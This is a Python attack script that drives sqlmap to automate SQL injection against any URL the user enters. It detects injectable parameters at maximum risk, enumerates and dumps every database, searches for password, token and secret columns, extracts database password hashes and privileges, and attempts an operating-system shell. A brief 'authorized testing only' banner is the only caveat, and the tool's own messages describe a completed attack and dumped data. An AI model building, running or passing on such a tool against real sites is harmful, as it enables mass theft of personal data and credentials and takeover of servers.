#!/usr/bin/env python3
"""
ULTIMATE SQLMAP AUTO-DUMP
Created by: mrzxx | Telegram: @Zxxtirwd
"""

import os
import sys
import time
import subprocess
from colorama import Fore, Style, init

init(autoreset=True)

# ASCII Art
SQLMAP_ASCII = Fore.GREEN + """
⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠋⠁⠀⠀⠈⠉⠙⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⢀⣠⣤⣤⣤⣤⣄⠀⠀⠀⠹⣿⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠾⣿⣿⣿⣿⠿⠛⠉⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡏⠀⠀⠀⣤⣶⣤⣉⣿⣿⡯⣀⣴⣿⡗⠀⠀⠀⠀⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⡈⠀⠀⠉⣿⣿⣶⡉⠀⠀⣀⡀⠀⠀⠀⢻⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⡇⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠇⠀⠀⠀⢸⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⠀⠀⠀⠉⢉⣽⣿⠿⣿⡿⢻⣯⡍⢁⠄⠀⠀⠀⣸⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠐⡀⢉⠉⠀⠠⠀⢉⣉⠀⡜⠀⠀⠀⠀⣿⣿⣿⣿⣿
⣿⣿⣿⣿⣿⣿⠿⠁⠀⠀⠀⠘⣤⣭⣟⠛⠛⣉⣁⡜⠀⠀⠀⠀⠀⠛⠿⣿⣿⣿
⡿⠟⠛⠉⠉⠀⠀⠀⠀⠀⠀⠀⠈⢻⣿⡀⠀⣿⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠉
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠁⠀⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
""" + Style.RESET_ALL

def print_header():
    os.system('clear' if os.name != 'nt' else 'cls')
    print(SQLMAP_ASCII)
    print(Fore.CYAN + "=" * 70)
    print(Fore.YELLOW + " " * 20 + "ULTIMATE SQLMAP AUTO-DUMP TOOL")
    print(Fore.CYAN + "=" * 70)
    print(Fore.GREEN + "   Created by: mrzxx")
    print(Fore.GREEN + "   Telegram: @Zxxtirwd")
    print(Fore.GREEN + "   Version: 2.0")
    print(Fore.CYAN + "=" * 70 + "\n")

def check_sqlmap():
    try:
        result = subprocess.run(['sqlmap', '--version'], 
                               capture_output=True, 
                               text=True, 
                               timeout=5)
        if result.returncode == 0:
            version_line = result.stdout.split('\n')[0]
            print(Fore.GREEN + f"[+] SQLMap Found: {version_line}")
            return True
    except:
        pass
    
    print(Fore.RED + "[!] SQLMap not found!")
    print(Fore.YELLOW + "[*] Install with: pip install sqlmap")
    print(Fore.YELLOW + "[*] Or download from: github.com/sqlmapproject/sqlmap")
    return False

def show_warning():
    print(Fore.RED + "\n" + "!" * 70)
    print(Fore.RED + "   WARNING: FOR AUTHORIZED TESTING ONLY!")
    print(Fore.RED + "   Use only on systems you own or have permission to test!")
    print(Fore.RED + "   The creator is not responsible for misuse!")
    print(Fore.RED + "!" * 70 + "\n")

def run_command(cmd):
    """Run SQLMap command with colored output"""
    print(Fore.CYAN + f"\n[*] Executing: {cmd}")
    print(Fore.YELLOW + "[*] This may take several minutes...")
    print(Fore.CYAN + "-" * 70)
    
    try:
        process = subprocess.Popen(
            cmd.split(),
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            universal_newlines=True,
            bufsize=1
        )
        
        while True:
            line = process.stdout.readline()
            if not line and process.poll() is not None:
                break
            
            if line:
                line = line.strip()
                # Color code the output
                if 'target url' in line.lower():
                    print(Fore.CYAN + line)
                elif 'testing' in line.lower() or 'scanning' in line.lower():
                    print(Fore.YELLOW + line)
                elif 'vulnerable' in line.lower() or 'injection' in line.lower():
                    print(Fore.GREEN + "[+] " + line)
                elif 'database' in line.lower():
                    print(Fore.MAGENTA + "[DB] " + line)
                elif 'table' in line.lower():
                    print(Fore.BLUE + "[TABLE] " + line)
                elif 'dump' in line.lower() or 'data' in line.lower():
                    print(Fore.GREEN + "[DATA] " + line)
                elif 'error' in line.lower() or 'failed' in line.lower():
                    print(Fore.RED + "[!] " + line)
                elif '--' in line or '==' in line:
                    print(Fore.WHITE + line)
                else:
                    print(Fore.WHITE + line)
        
        print(Fore.CYAN + "-" * 70)
        return True
        
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Interrupted by user")
        return False
    except Exception as e:
        print(Fore.RED + f"[!] Error: {str(e)}")
        return False

def full_auto_dump(url):
    """Perform full automated SQL injection attack and data dump"""
    
    print(Fore.GREEN + f"\n[+] TARGET: {url}")
    print(Fore.GREEN + "[+] STARTING FULL AUTOMATED ATTACK...")
    print(Fore.CYAN + "=" * 70)
    
    # Step 1: Detect SQL injection
    print(Fore.YELLOW + "\n[1] DETECTING SQL INJECTION VULNERABILITIES...")
    cmd1 = f'sqlmap -u "{url}" --batch --level=5 --risk=3 --threads=10'
    if not run_command(cmd1):
        return False
    
    time.sleep(2)
    
    # Step 2: Get databases
    print(Fore.YELLOW + "\n[2] ENUMERATING DATABASES...")
    cmd2 = f'sqlmap -u "{url}" --batch --dbs --threads=10'
    if not run_command(cmd2):
        return False
    
    time.sleep(2)
    
    # Step 3: Get current database
    print(Fore.YELLOW + "\n[3] GETTING CURRENT DATABASE...")
    cmd3 = f'sqlmap -u "{url}" --batch --current-db'
    if not run_command(cmd3):
        return False
    
    time.sleep(2)
    
    # Step 4: Get tables
    print(Fore.YELLOW + "\n[4] ENUMERATING TABLES...")
    cmd4 = f'sqlmap -u "{url}" --batch --tables --threads=10'
    if not run_command(cmd4):
        return False
    
    time.sleep(2)
    
    # Step 5: Dump ALL data
    print(Fore.YELLOW + "\n[5] DUMPING ALL DATA (This may take a while)...")
    cmd5 = f'sqlmap -u "{url}" --batch --dump-all --threads=10 --output-dir=./dump_results'
    if not run_command(cmd5):
        return False
    
    time.sleep(2)
    
    # Step 6: Get columns and schema
    print(Fore.YELLOW + "\n[6] GETTING DATABASE SCHEMA...")
    cmd6 = f'sqlmap -u "{url}" --batch --schema --threads=10'
    if not run_command(cmd6):
        return False
    
    time.sleep(2)
    
    # Step 7: Search for sensitive data
    print(Fore.YELLOW + "\n[7] SEARCHING FOR SENSITIVE DATA...")
    sensitive_cols = "username,password,email,hash,token,secret,key,credential"
    cmd7 = f'sqlmap -u "{url}" --batch --search -C "{sensitive_cols}"'
    if not run_command(cmd7):
        return False
    
    time.sleep(2)
    
    # Step 8: Try to get OS shell
    print(Fore.YELLOW + "\n[8] ATTEMPTING OS INTERACTION...")
    cmd8 = f'sqlmap -u "{url}" --batch --os-shell'
    run_command(cmd8)
    
    # Step 9: Additional enumeration
    print(Fore.YELLOW + "\n[9] ADDITIONAL ENUMERATION...")
    cmd9 = f'sqlmap -u "{url}" --batch --passwords --privileges --roles --users'
    run_command(cmd9)
    
    print(Fore.GREEN + "\n" + "=" * 70)
    print(Fore.GREEN + "[+] FULL AUTOMATED ATTACK COMPLETED!")
    print(Fore.GREEN + f"[+] Data dumped to: ./dump_results/")
    print(Fore.GREEN + "[+] Check the output above for extracted data")
    print(Fore.CYAN + "=" * 70)
    
    return True

def main():
    print_header()
    
    if not check_sqlmap():
        sys.exit(1)
    
    show_warning()
    
    # Get target URL
    print(Fore.YELLOW + "[?] Enter target URL with parameter")
    print(Fore.YELLOW + "[?] Example: http://example.com/page.php?id=1")
    print(Fore.CYAN + "-" * 70)
    
    url = input(Fore.CYAN + "[>] Target URL: " + Fore.WHITE).strip()
    
    if not url:
        print(Fore.RED + "[!] No URL provided. Exiting...")
        sys.exit(1)
    
    # Add http:// if missing
    if not url.startswith('http'):
        url = 'http://' + url
    
    print(Fore.CYAN + "-" * 70)
    
    # Confirm attack
    print(Fore.RED + "\n[!] READY TO LAUNCH FULL ATTACK!")
    print(Fore.RED + f"[!] Target: {url}")
    print(Fore.YELLOW + "[!] This will perform complete SQL injection and data dump")
    print(Fore.YELLOW + "[!] Press Ctrl+C to cancel at any time")
    
    confirm = input(Fore.CYAN + "\n[?] Start attack? (y/N): " + Fore.WHITE).strip().lower()
    
    if confirm != 'y':
        print(Fore.RED + "[!] Attack cancelled")
        sys.exit(0)
    
    # Start the attack
    try:
        success = full_auto_dump(url)
        
        if success:
            print(Fore.GREEN + "\n" + "=" * 70)
            print(Fore.GREEN + "   ATTACK SUCCESSFULLY COMPLETED!")
            print(Fore.GREEN + "   All data has been dumped")
            print(Fore.GREEN + "   Check the output above for results")
            print(Fore.CYAN + "=" * 70)
        else:
            print(Fore.RED + "\n[!] Attack failed or was interrupted")
        
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Attack interrupted by user")
    except Exception as e:
        print(Fore.RED + f"\n[!] Error during attack: {str(e)}")
    
    # Final message
    print(Fore.CYAN + "\n" + "=" * 70)
    print(Fore.YELLOW + "   Thank you for using Ultimate SQLMap Auto-Dump")
    print(Fore.YELLOW + "   Created by: mrzxx | Telegram: @Zxxtirwd")
    print(Fore.CYAN + "=" * 70)

if __name__ == "__main__":
    main()
